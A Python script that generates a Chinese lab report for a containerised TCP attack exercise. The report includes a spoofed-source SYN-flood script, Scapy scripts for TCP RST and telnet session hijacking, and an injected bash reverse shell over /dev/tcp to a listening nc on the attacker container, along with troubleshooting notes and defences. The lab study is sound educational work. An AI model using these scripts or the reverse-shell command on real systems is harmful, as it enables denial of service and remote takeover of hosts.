# -*- coding: utf-8 -*-
import os
import docx
from docx.shared import Pt, Cm
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.oxml.ns import qn
from docx.oxml import OxmlElement

TEMPLATE = r"D:\forcollege\wlgfjs\homework\lab11_doc_2023141420127_updated.docx"
OUT = r"D:\forcollege\wlgfjs\homework\lab12_doc_2023141420127.docx"
PIC = r"D:\forcollege\wlgfjs\实验-TCP攻击实验\pic"

doc = docx.Document(TEMPLATE)

# 1) 修改封面作业名称
cover_name = doc.paragraphs[9]
for r in cover_name.runs:
    if "竞态条件" in r.text:
        r.text = " 实验-TCP/IP 攻击实验"

# 2) 删除模板正文(保留封面)
for p in list(doc.paragraphs[13:]):
    p._p.getparent().remove(p._p)

FIG = [0]


def cn(t):
    for a, b in [(",", "，"), (":", "："), (";", "；"), ("(", "（"), (")", "）"), ("?", "？"), ("!", "！")]:
        t = t.replace(a, b)
    return t


def heading1(text, page_break=False):
    p = doc.add_paragraph(style="Heading 1")
    p.add_run(text)
    pPr = p._p.get_or_add_pPr()
    numPr = OxmlElement("w:numPr")
    ilvl = OxmlElement("w:ilvl"); ilvl.set(qn("w:val"), "0")
    numId = OxmlElement("w:numId"); numId.set(qn("w:val"), "2")
    numPr.append(ilvl); numPr.append(numId)
    pStyle = pPr.find(qn("w:pStyle"))
    if pStyle is not None:
        pStyle.addnext(numPr)
    else:
        pPr.insert(0, numPr)
    if page_break:
        p.paragraph_format.page_break_before = True
    return p


def sub(text):
    p = doc.add_paragraph(style="Normal")
    r = p.add_run(cn(text))
    r.bold = True
    p.paragraph_format.space_before = Pt(10)
    p.paragraph_format.space_after = Pt(4)
    p.paragraph_format.keep_with_next = True
    return p


def body(text):
    p = doc.add_paragraph(style="Normal")
    p.add_run(cn(text))
    return p


def code(text):
    p = doc.add_paragraph(style="Normal")
    pf = p.paragraph_format
    pf.first_line_indent = Pt(0)
    pf.left_indent = Pt(18)
    pf.line_spacing = 1.0
    pf.space_before = Pt(3)
    pf.space_after = Pt(6)
    pPr = p._p.get_or_add_pPr()
    shd = OxmlElement("w:shd")
    shd.set(qn("w:val"), "clear")
    shd.set(qn("w:color"), "auto")
    shd.set(qn("w:fill"), "F5F5F5")
    pPr.append(shd)
    for i, line in enumerate(text.split("\n")):
        if i:
            p.add_run().add_break()
        r = p.add_run(line)
        r.font.name = "Consolas"
        r.font.size = Pt(9)
        r._element.get_or_add_rPr().rFonts.set(qn("w:eastAsia"), "宋体")
    return p


def figure(fname, caption):
    FIG[0] += 1
    p = doc.add_paragraph(style="Normal")
    pf = p.paragraph_format
    pf.alignment = WD_ALIGN_PARAGRAPH.CENTER
    pf.first_line_indent = Pt(0)
    pf.line_spacing = 1.0
    pf.space_before = Pt(6)
    pf.space_after = Pt(3)
    pf.keep_with_next = True
    p.add_run().add_picture(os.path.join(PIC, fname), width=Cm(14.6))
    c = doc.add_paragraph(style="Normal")
    cf = c.paragraph_format
    cf.alignment = WD_ALIGN_PARAGRAPH.CENTER
    cf.first_line_indent = Pt(0)
    cf.line_spacing = 1.0
    cf.space_after = Pt(8)
    r = c.add_run(f"图{FIG[0]}  {cn(caption)}")
    r.font.size = Pt(10.5)
    r.font.name = "Times New Roman"
    r._element.get_or_add_rPr().rFonts.set(qn("w:eastAsia"), "宋体")


# ==================== 作业题目 ====================
heading1("作业题目", page_break=True)
body("本实验利用 Docker 容器搭建攻击机与受害主机,针对 TCP 协议完成 SYN 泛洪、TCP RST、会话劫持和反向 shell 四项攻击,并对 Ubuntu 的防护机制进行分析。具体任务如下:")
body("（1）任务 1 SYN 泛洪:补全 synflood.py,向 victim(10.9.0.5)的 23 端口发送伪造源 IP 的 SYN 报文,观察半开连接队列;通过多实例、缩小队列等方式提高攻击成功率;再用讲义提供的 C 版 synflood.c 进行对比;最后开启 SYN cookie 重新攻击并比较结果。")
body("（2）任务 2 TCP RST 攻击:使用 Scapy 构造 RST 报文,切断 user 与 victim 之间已建立的 telnet 连接。")
body("（3）任务 3 TCP 会话劫持:向已建立的 telnet 会话中注入命令,使 victim 执行攻击者指定的命令。")
body("（4）任务 4 反向 shell:通过会话劫持注入反向 shell 命令,使 victim 主动连接攻击机的 9090 端口,获得可交互的 shell。")
body("（5）提交要求:提交带截图的详细实验报告,描述所做的工作与观察到的现象,对有趣或意外的结果给出解释;列出重要代码段并附解释。")

# ==================== 实验过程 ====================
heading1("实验过程")
sub("（一）TCP 协议与本次攻击的基本原理")
body("TCP 建立连接需要三次握手:客户端发送 SYN,服务器回复 SYN+ACK 并把该连接放入半开连接队列,客户端再发送 ACK 后才完成建立。半开连接队列的长度由 net.ipv4.tcp_max_syn_backlog 控制,其中约 1/4 的槽位保留给“已证明可达”的客户端。若攻击者用伪造源地址持续发送 SYN 而不完成握手,队列就会被占满,正常客户端无法建立连接,这就是 SYN 泛洪。")
body("TCP 连接建立后,任何一端收到一个序列号落在接收窗口内的 RST 报文都会立即关闭连接,而报文内容并不需要与真实连接完全一致。因此攻击者只要嗅探到一条已建立的连接,就可以伪造 RST 将其切断;同理,若伪造携带数据的报文且序列号/确认号正确,就能把数据注入会话,这就是会话劫持。反向 shell 则是在劫持成功后让受害主机主动连回攻击机,从而获得一个可交互的 shell。")

sub("（二）任务 1:SYN 泛洪与 SYN cookie")
body("讲义提供的 synflood.py 只给出框架,需要补全目标地址与端口。补全后的程序循环发送随机源 IP、随机源端口、随机序列号的 SYN 报文,代码如下:")
code("""#!/usr/bin/env python3
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

ip = IP(dst="10.9.0.5")          # victim
tcp = TCP(dport=23, flags='S')   # telnet
pkt = ip / tcp

while True:
    pkt[IP].src = str(IPv4Address(getrandbits(32)))
    pkt[TCP].sport = getrandbits(16)
    pkt[TCP].seq = getrandbits(32)
    send(pkt, verbose=0)""")
body("Scapy 每构造并发送一个包都要经过 Python 解释器,速率有限,单实例往往只能把队列维持在较低水平。提高成功率的方法有两种:一是并行运行多个实例,让释放出来的槽位立刻被新的 SYN 占满;二是把 victim 的队列调小。实测把 tcp_max_syn_backlog 调成 80 后,5 个实例即可稳定阻断新连接。讲义还提供了 C 版 synflood.c:在 VM 上执行 gcc -o synflood synflood.c 编译,再到 attacker 容器中运行 ./synflood 10.9.0.5 23。讲义指出 C 版单进程的发包速率远高于 Python,能更快占满队列,这也是两者最明显的差异。")
body("SYN cookie 是内核的防护机制:开启后服务器不再为每个半开连接分配队列槽位,而是把连接状态编码进 SYN+ACK 的序列号中,收到合法 ACK 后再重建连接。因此即使攻击仍在进行,正常客户端也能完成握手。对应命令为 sysctl -w net.ipv4.tcp_syncookies=1。")

sub("（三）任务 2:RST 攻击")
body("用 Scapy 构造 RST 报文,源地址、源端口取自被攻击的客户端连接,dport 为 23,flags 设为 R,seq 必须落在服务器的接收窗口内。最稳妥的取值是“服务器期望的下一个字节”,即客户端→服务器报文中“下一个序列号”,或服务器→客户端报文中的 ack 字段。示例脚本如下:")
code("""#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.7", dst="10.9.0.5")      # 客户端 -> 服务器
tcp = TCP(sport=45250, dport=23, flags="R", seq=923696642)
pkt = ip / tcp
ls(pkt)
send(pkt, verbose=0)""")
body("由于序号随时间推进,手工填写的脚本很容易因为“抓包后过了几秒才发送”而导致 seq 过期。为此又编写了自动版本:脚本先嗅探一个客户端→服务器的报文,计算 seq = 报文序号 + 载荷长度,并立即发送 RST,整个过程在毫秒级完成,成功率明显更高。")

sub("（四）任务 3:TCP 会话劫持")
body("会话劫持与 RST 类似,只是把 flags 改为 PA 并在 TCP 之后携带数据。seq 取客户端下一个要发送的字节号,ack 取服务器的下一个字节号,数据末尾加换行符让远端 shell 执行命令。示例脚本如下:")
code("""#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.7", dst="10.9.0.5")
tcp = TCP(sport=59342, dport=23, flags="PA",
          seq=476630819, ack=1377035343)
data = "touch /tmp/hijacked\\n"
pkt = ip / tcp / data
send(pkt, verbose=0)""")
body("脚本同样采用“嗅探后立即发送”的写法:抓到客户端→服务器的报文后,seq 取该报文的“下一个序列号”,ack 取该报文的 ack 字段,然后立刻注入。成功与否通过 victim 上是否出现 /tmp/hijacked 或 /tmp/id.txt 来验证。")

sub("（五）任务 4:反向 shell")
body("反向 shell 命令为 /bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1:其中 -i 表示交互式 shell,> /dev/tcp/10.9.0.1/9090 把标准输出重定向到 TCP 连接,0<&1 让标准输入来自同一连接,2>&1 把错误输出也重定向过去。攻击机先在 9090 端口用 nc -lnv 9090 监听,再用会话劫持把该命令注入 telnet 会话。受害主机的登录 shell 是 bash,因此 /dev/tcp 可用;命令以换行结尾,注入后立即执行。")

# ==================== 实验环境 ====================
heading1("实验环境与网络拓扑")
body("实验在 Windows 主机上的 VMware Workstation 虚拟机中完成,客户机为 SEED Ubuntu 20.04(x86_64),分配 2 个虚拟 CPU 和 8 GB 内存,网络采用 NAT 模式。VM 内使用 Docker Compose 搭建 4 个容器,攻击机为 host 模式,因此可以嗅探全部容器流量。")
body("容器拓扑如下:seed-attacker(10.9.0.1,攻击机)、victim(10.9.0.5,受害服务器,运行 telnet 服务且配置为 privileged)、user1(10.9.0.6,客户端)、user2(10.9.0.7,客户端)。四个容器位于同一 Docker 网络 10.9.0.0/24,容器内均有 seed 帐户(口令 dees)。实验所用工具包括 Python3 + Scapy、gcc、tcpdump、telnet 与 nc。")
body("攻击脚本统一放在 Labsetup 的 volumes 目录中,该目录挂载到容器的 /volumes,因此在 VM 上用编辑器编写脚本,再在 attacker 容器里运行即可。实验前还在 victim 上确认了 telnet 23 端口处于监听状态、SYN cookie 已关闭、tcp_max_syn_backlog 为 512(系统按内存自动设定)。")

# ==================== 实验步骤 ====================
heading1("实验步骤")
sub("（一）启动容器并核对环境")
body("在 Labsetup 目录执行 dcbuild 与 dcup,再用 dockps 查看四个容器。进入各容器核对 IP、telnet 服务、Scapy 版本和 seed 帐户,如图 1 至图 4 所示。")
figure("屏幕截图 2026-11-30 164014.png", "构建、启动容器并查看四个容器")
figure("屏幕截图 2026-11-30 164157.png", "user2 容器 IP 与 seed 帐户")
figure("屏幕截图 2026-11-30 165030.png", "victim 容器 IP、23 端口监听及 sysctl 取值")
figure("屏幕截图 2026-11-30 165207.png", "attacker 容器 IP、共享目录与 Scapy 版本")

sub("（二）任务 1:SYN 泛洪攻击")
body("先在 victim 上把半开连接队列调成 80 并清除 proven destination 缓存(图 5)。在 attacker 中运行多个 synflood.py 实例(图 6,5 个实例),从 user2 测 telnet:队列被占满后,客户端停在 Trying 并最终超时,如图 7 所示,说明 DoS 生效。")
figure("屏幕截图 2026-11-30 171612.png", "把队列调成 80 并清理 tcp_metrics 缓存")
figure("屏幕截图 2026-11-30 172442.png", "5 个 Python 实例攻击时的队列计数与客户端缓存")
figure("屏幕截图 2026-11-30 191232.png", "队列占满后 telnet 无法连接(DoS 成功)")
body("任务 1.3 在 victim 上开启 SYN cookie 后再次攻击:此时 SYN_RECV 计数仍然很高,但 telnet 可以正常建立连接并登录(图 8、图 9),说明 SYN cookie 让服务器不再依赖半开连接队列完成握手。")
figure("屏幕截图 2026-11-30 193316.png", "开启 SYN cookie 后队列计数与 telnet 连接")
figure("屏幕截图 2026-11-30 193520.png", "开启 SYN cookie 后仍能正常登录 victim")

sub("（三）任务 2:TCP RST 攻击")
body("在 user2 上建立 telnet 会话并保持空闲,在 attacker 中抓取 10.9.0.5 与 10.9.0.7 之间的报文(图 10)。可以看到带数据的报文 Flags 为 [P.],seq 为“起始序号:下一个序号”的形式;纯 ACK 报文 length 为 0,不显示 seq。")
figure("屏幕截图 2026-11-30 193930.png", "抓取 telnet 数据报文的 seq/ack")
body("用嗅探脚本取到一次真实的 sport、seq 与 ack(图 11),据此手工填写 rst.py;随后改用“嗅探后立即发送”的自动脚本(图 12),RST 一发出,telnet 窗口立即显示 Connection closed by foreign host.(图 13)。")
figure("屏幕截图 2026-11-30 201116.png", "从报文中取得 sport、seq(next)与 ack")
figure("屏幕截图 2026-11-30 195743.png", "嗅探后立即发送 RST 的自动脚本")
figure("屏幕截图 2026-11-30 200328.png", "RST 攻击成功,telnet 连接被切断")

sub("（四）任务 3:TCP 会话劫持")
body("重新建立一条 telnet 会话并保持空闲,随后运行 hijack.py:它嗅探到报文后立刻注入命令 id > /tmp/id.txt(早期也用 touch /tmp/hijacked 做过验证)(图 14)。在 victim 上可以看到该文件中的 uid=1000(seed),证明命令确实在受害主机上执行(图 15)。")
figure("屏幕截图 2026-11-30 212037.png", "hijack.py 注入命令并打印抓到的序号")
figure("屏幕截图 2026-11-30 213912.png", "注入成功:victim 上生成 /tmp/id.txt")

sub("（五）任务 4:反向 shell")
body("在 attacker 上执行 nc -lnv 9090 监听,再通过会话劫持注入反向 shell 命令。nc 窗口随即显示 Connection received on 10.9.0.5,并出现 seed@0073b1fad7b8 的 shell 提示符,证明已经获得 victim 上的交互式 shell(图 16)。")
figure("屏幕截图 2026-11-30 215823.png", "反向 shell 建立成功并获取 victim 的 shell")

# ==================== 有趣的观察 ====================
heading1("有趣的观察")
body("本次实验并不是一次成功的流程,中间反复踩坑。下面这些现象有的来自环境,有的来自协议细节,但都直接影响了攻击结果,记录下来比最终的“成功截图”更有价值。")

sub("1. 虚拟机先“断网”了")
body("实验一开始 Docker 连镜像都拉不下来,报错是 lookup registry-1.docker.io on 127.0.0.53:53: server misbehaving。检查后发现 ens33 处于 DOWN 且没有 IP,ping 8.8.8.8 完全不通;而 ping www.baidu.com 却返回 198.18.0.5 并能通——这是宿主机 Clash 的 fake-IP 段,说明 DNS 被接管但网卡并没有真正连上。执行 ip link set ens33 up 和 dhclient ens33 后拿到 192.168.141.132,再给 Docker 配置宿主机代理才恢复。还有一次 curl -x http://192.168.141.1:7897 没有反应,原因是宿主机 Clash 没开“允许局域网连接”。这些都不是实验本身的问题,却最容易让人误以为实验环境坏了。")

sub("2. 队列只有 130,为什么还能连上")
body("最初把 backlog 调成 130,开了 3 个 Python 实例,看到 SYN_RECV 只有 130,但从 user2 仍然可以 telnet 进去(图 17)。原因有两个:一是 130 的队列实际容量约为 3/4×130≈97,130 已经是很高的计数但攻击速率与超时释放达到平衡,槽位会不断被释放;二是这台 victim 的 SYN cookie 当时仍是开启状态,队列满时内核直接用 cookie 完成握手,连接自然成功。把 tcp_syncookies 设为 0 并加大实例数之后,连接才被真正阻断。")
figure("屏幕截图 2026-11-30 170744.png", "backlog 为 512、队列 130 时仍能进行连接尝试")

sub("3. proven destination:连过一次的客户端会“免疫”")
body("在 SYN 泛洪中,即使队列已经满了,曾经成功连接过 victim 的客户端仍然能连上。ip tcp_metrics show 能看到 10.9.0.7 的缓存项(图 18、图 19),这是内核为“已证明可达”的客户端保留的槽位。每次测试前都要在 victim 上执行 ip tcp_metrics flush,并且不要用刚刚连成功过的客户端去测,否则结论会是错的。")
figure("屏幕截图 2026-11-30 171157.png", "victim 把 10.9.0.7 记为 proven destination")
figure("屏幕截图 2026-11-30 172058.png", "清空缓存前的 tcp_metrics 与 SYN cookie 状态")

sub("4. 把“登录失败”误当成攻击成功")
body("有一次 telnet 已经出现 login: 提示,但输入密码后显示 Login incorrect,随后又出现 Login timed out after 60 seconds,看起来像被攻击切断了。实际上 Login incorrect 只是密码输错,而 timed out 是 telnet 自身的登录超时;真正判断 DoS 是否成功,要看客户端是否停在 Trying 或 Connection timed out,以及 victim 上 SYN_RECV 是否处于容量上限(图 20)。")
figure("屏幕截图 2026-11-30 171145.png", "登录失败/超时并不等于攻击成功")

sub("5. tcpdump 只显示 length 0,根本没有 seq")
body("手工做 RST 时,抓包结果里全是 Flags [.]、length 0 的纯 ACK,看不到 seq。原因是 tcpdump 对不携带数据的 ACK 会省略序列号;必须在客户端执行一条命令(例如 echo hello 回车),抓到 Flags [P.] 的报文才会有 seq(图 21)。另一个坑是 telnet 处于行模式,只敲字母不按回车时字符还留在本地,抓包自然没有流量。")
figure("屏幕截图 2026-11-30 211256.png", "带数据的报文显示 seq/ack,纯 ACK 只显示 length 0")
sub("6. 手工 RST 反复失败:源 IP 和会话对不上")
body("手工 RST 试了很多次都不生效,后来对比才发现:抓包来自 user2(10.9.0.7)的会话,但 rst.py 里写的是 src=10.9.0.6(图 22、图 23)。源 IP 与连接的客户端不一致,服务器当然不会把这条 RST 当成该连接的报文;同时,手工填写 seq 后隔几秒才发送,序号也可能已经过期。改为“嗅探后立即发送、源 IP/端口全部取自报文”的自动脚本后一次成功。")
figure("屏幕截图 2026-11-30 201753.png", "手工 rst.py 中源 IP 与抓包会话不一致")
figure("屏幕截图 2026-11-30 202712.png", "RST 发出后会话仍然存活,说明报文未被接受")

sub("7. 嗅探脚本被 Ctrl-C 打断会报 IndexError")
body("rst.py 用 sniff(count=1)[0] 取报文,脚本等待期间按 Ctrl-C 会让 sniff 返回空列表,紧接着 [0] 就抛出 IndexError: list index out of range(图 24)。这提醒我:嗅探类脚本要么保持运行等待触发,要么把异常处理写好,不能用“先随便按按看反应”的方式调试。")
figure("屏幕截图 2026-11-30 210932.png", "Ctrl-C 中断 sniff 导致 IndexError")

sub("8. 多条 telnet 会话让注入“打偏”")
body("中途 victim 上同时存在多条 ESTAB 的 telnet 会话,脚本嗅探到的可能是后台那条会话的报文,注入自然打在了没在看的窗口上;表现为“脚本说 injected,但前台窗口毫无反应”。用 ss -H -tnp state established '( sport = :23 )' 查清所有会话,把多余的按 PID 杀掉,只保留一条后再注入,问题就消失了。")

sub("9. 把 Python 语句敲进了 bash")
body("调试 CMD 时,直接在 shell 里输入 CMD = b\"echo hello > /tmp/hi.txt\\n\",结果 bash 报 MD: command not found(图 25)。这是把“编辑脚本内容”误当成“执行命令”:CMD 是脚本里的变量,应该在编辑器/heredoc 里改,改完再运行 Python。类似的小错误在紧张的实验里很容易出现,但会浪费大量时间。")
figure("屏幕截图 2026-11-30 214255.png", "在 bash 中误输入 Python 赋值语句")

sub("10. 忘记停掉的泛洪进程")
body("做 RST 和劫持时,victim 的抓包一直在滚,后来发现是上一阶段启动的 8 个 synflood.py 还在后台运行。用 pkill -f synflood.py 全部结束(图 26),队列计数从 65 降到 57、再降到 1,流量才安静下来。实验各阶段之间一定要清理上一阶段的进程,否则后续抓包、注入都会被干扰。")
figure("屏幕截图 2026-11-30 213721.png", "结束残留的 8 个泛洪进程后队列逐渐清空")

# ==================== 心得体会 ====================
p = doc.add_paragraph(style="Normal")
r = p.add_run("心得体会")
r.bold = True
r.font.size = Pt(14)
p.paragraph_format.space_before = Pt(12)

for t in [
    "这次实验让我把 TCP 从“课本上的三次握手”变成了可以亲手操纵的协议。SYN 泛洪让我理解了半开连接队列和 SYN cookie 的关系:攻击能否成功,不取决于发了多少包,而取决于队列是否被真正占满、以及内核有没有启用 cookie。把 backlog 从 512 调到 80、再配合多实例,成功率的变化非常直观。",
    "RST 和会话劫持则让我第一次认真对待序列号。以前觉得 seq/ack 只是抓包里的两列数字,实验中发现它们决定了伪造报文能否被接受:抓包后晚几秒发送、源 IP 或端口写错、甚至多条会话混在一起,都会让攻击失效。最后改用“嗅探到报文后立刻计算并发送”的方式才稳定成功,这让我理解了“时间窗口”在真实攻击中的分量。",
    "反向 shell 的成功让我印象最深:nc 窗口里出现 victim 的 shell 提示符时,前面所有的排错都值了。同时也意识到 telnet 明文传输的可怕——攻击者不需要破解密码,只要能在链路上嗅探并伪造报文,就能切断连接、注入命令甚至拿到 shell。实际系统中应使用 SSH 等加密协议,并配合随机化序列号、SYN cookie 等机制。",
    "最后,这次实验的“坑”几乎和攻击本身一样多:网卡没连上、DNS 返回 fake-IP、SYN cookie 默认开启、proven destination 缓存、tcpdump 省略 seq、多条 telnet 会话、残留的泛洪进程……每一个都足以让结果看起来“莫名其妙”。我最大的收获是学会了先分层验证:先确认网络通不通,再确认会话是否存在,再确认报文是否被接受,而不是一上来就怀疑脚本写错。"
]:
    body(t)

doc.save(OUT)
print("saved:", OUT, "figures:", FIG[0], "paragraphs:", len(doc.paragraphs))
